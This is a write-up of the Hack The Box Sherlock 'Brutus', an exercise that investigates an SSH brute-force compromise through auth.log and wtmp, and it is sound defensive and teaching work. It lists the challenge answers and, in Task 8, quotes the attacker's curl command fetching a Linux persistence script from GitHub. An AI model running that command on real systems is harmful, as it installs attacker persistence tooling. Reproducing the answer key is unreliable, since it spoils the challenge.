# Brutus — Hack The Box Sherlock

## Challenge Information

- **Platform:** Hack The Box
- **Challenge:** Brutus
- **Category:** Sherlock
- **Focus:** Linux Log Analysis, SSH Authentication, Persistence, MITRE ATT&CK
- **Tools:** Linux Terminal, grep, Python

## Investigation Findings

### Task 1 — Identifying the Attacker's IP Address

**Finding:** `65.2.161.68`

Analysis of `auth.log` revealed multiple failed SSH login attempts originating from the same IP address, identifying the source of the brute-force attack.

![Evidence](Scrennshots-Brutus/01-IP-evidence.png)

### Task 2 — Identifying the Compromised Account

**Finding:** `root`

Successful SSH authentication entries in `auth.log` showed that the attacker gained access to the root account.

![Evidencet](Scrennshots-Brutus/02-user.png)

### Task 3 — Identifying the Manual Login Timestamp

**Finding:** `2024-03-06 06:32:45 UTC`

The `wtmp` artifact was analyzed using a Python utility to identify the attacker's interactive terminal session. The timestamp was converted to UTC.

![Evidence](Scrennshots-Brutus/03-manual-login-time.png)
### Task 4 — Identifying the SSH Session Number

**Finding:** `37`

By examining successful SSH authentication entries and correlating them with session creation events, I identified the session assigned to the attacker's manual root login.
![Evidence](Scrennshots-Brutus/04-session.png)

### Task 5 — Identifying the Backdoor Account

**Finding:** `cyberjunkie`

The logs revealed the creation of a new user account named `cyberjunkie`. Further investigation showed that the account was added to the `sudo` group, granting it elevated privileges.

![Evidence](Scrennshots-Brutus/05-new-user.png)

### Task 6 — Identifying the MITRE ATT&CK Sub-technique

**Finding:** `T1136.001`

The persistence technique corresponds to **Create Account: Local Account**, under the MITRE ATT&CK persistence tactic.
![Evidence](Scrennshots-Brutus/06-MITRE-ATT&CK.png)

### Task 7 — Identifying the First SSH Session End Time

**Finding:** `2024-03-06 06:37:24`

The authentication logs were examined to identify when the attacker's initial SSH session ended.

![Evidence](Scrennshots-Brutus/07-Disconnect.png)
### Task 8 — Identifying the Sudo Command

**Finding:**

`/usr/bin/curl https://raw.githubusercontent.com/montysecurity/linper/main/linper.sh`

The investigation of sudo-related log entries revealed that the attacker used elevated privileges to execute a curl command targeting a remote shell script.

![Evidence](Scrennshots-Brutus/08-sudo.png)

## Lessons Learned

- Linux authentication logs can reveal failed and successful SSH login attempts.
- SSH authentication events can be correlated with session creation and termination records.
- The `wtmp` artifact provides valuable information about login sessions.
- Linux user-management logs can reveal account creation and privilege escalation.
- Membership in the `sudo` group provides elevated privileges.
- MITRE ATT&CK helps classify attacker behavior and persistence techniques.
- Commands executed with sudo can reveal post-compromise activity.

## Questions to Explore

- How can SSH brute-force attacks be detected automatically?
- How can Linux login artifacts be correlated during an investigation?
- What techniques can attackers use to maintain persistence on Linux systems?
- How can suspicious sudo commands and downloaded scripts be investigated?